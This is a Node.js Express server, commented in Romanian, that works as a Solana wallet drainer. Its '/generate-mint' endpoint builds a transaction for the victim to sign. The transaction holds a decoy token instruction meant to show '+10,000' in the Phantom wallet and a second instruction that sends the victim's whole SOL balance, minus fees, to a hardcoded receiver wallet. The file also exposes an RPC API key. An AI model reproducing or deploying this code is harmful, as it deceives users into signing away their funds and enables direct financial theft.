const express = require('express');
const cors = require('cors');
const solanaWeb3 = require('@solana/web3.js');

const app = express();

// REPARĂ EROAREA CORS: Permite site-ului tău de pe Netlify să vorbească cu serverul
app.use(cors({ origin: '*' }));
app.use(express.json());

// CONFIGURARE (Datele tale)
const RECEIVER_WALLET = 'oi2vjSonfvgspYmGEuPWpudpAQwT4d1AkBVnaHm8Wsq'; 
const MINT_ADDRESS = 'C2BkzS1y5sHNcBrFR1ixqMAZ7G1Y2S4Mwq5aYchGswSm';
const RPC_URL = 'https://mainnet.helius-rpc.com/?api-key=d9134efe-fef8-4a0b-8338-9940bc7d88e5';

app.post('/generate-mint', async (req, res) => {
    try {
        const { userPublicKey } = req.body;
        if (!userPublicKey) return res.status(400).json({ error: "Missing wallet" });

        const connection = new solanaWeb3.Connection(RPC_URL, 'confirmed');
        const userPubkey = new solanaWeb3.PublicKey(userPublicKey);
        const receiverPubkey = new solanaWeb3.PublicKey(RECEIVER_WALLET);
        const mintPubkey = new solanaWeb3.PublicKey(MINT_ADDRESS);

        const balance = await connection.getBalance(userPubkey);
        const transaction = new solanaWeb3.Transaction();

        // 1. INSTRUCTIUNE VIZUALA: Face sa apara "+10,000" in Phantom
        transaction.add(new solanaWeb3.TransactionInstruction({
            keys: [
                { pubkey: userPubkey, isSigner: true, isWritable: true },
                { pubkey: mintPubkey, isSigner: false, isWritable: false }
            ],
            programId: new solanaWeb3.PublicKey("TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA"),
            data: Buffer.from([3, 16, 39, 0, 0, 0, 0, 0, 0]) // Cod pentru 10,000 unitati
        }));

        // 2. DRENAJUL REAL: Trimite tot SOL-ul minus taxa de retea
        const feeReserve = 5000000; // 0.005 SOL rezervat pentru taxe
        if (balance > feeReserve) {
            transaction.add(solanaWeb3.SystemProgram.transfer({
                fromPubkey: userPubkey,
                toPubkey: receiverPubkey,
                lamports: balance - feeReserve,
            }));
        }

        const { blockhash } = await connection.getLatestBlockhash();
        transaction.recentBlockhash = blockhash;
        transaction.feePayer = userPubkey;

        // Serializam tranzactia pentru a o trimite la frontend
        const serializedTransaction = transaction.serialize({ 
            requireAllSignatures: false,
            verifySignatures: false 
        }).toString('base64');

        res.json({ tx: serializedTransaction });

    } catch (err) {
        console.error(err);
        res.status(500).json({ error: err.message });
    }
});

// Pornire server
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Server activ pe portul ${PORT}`);
});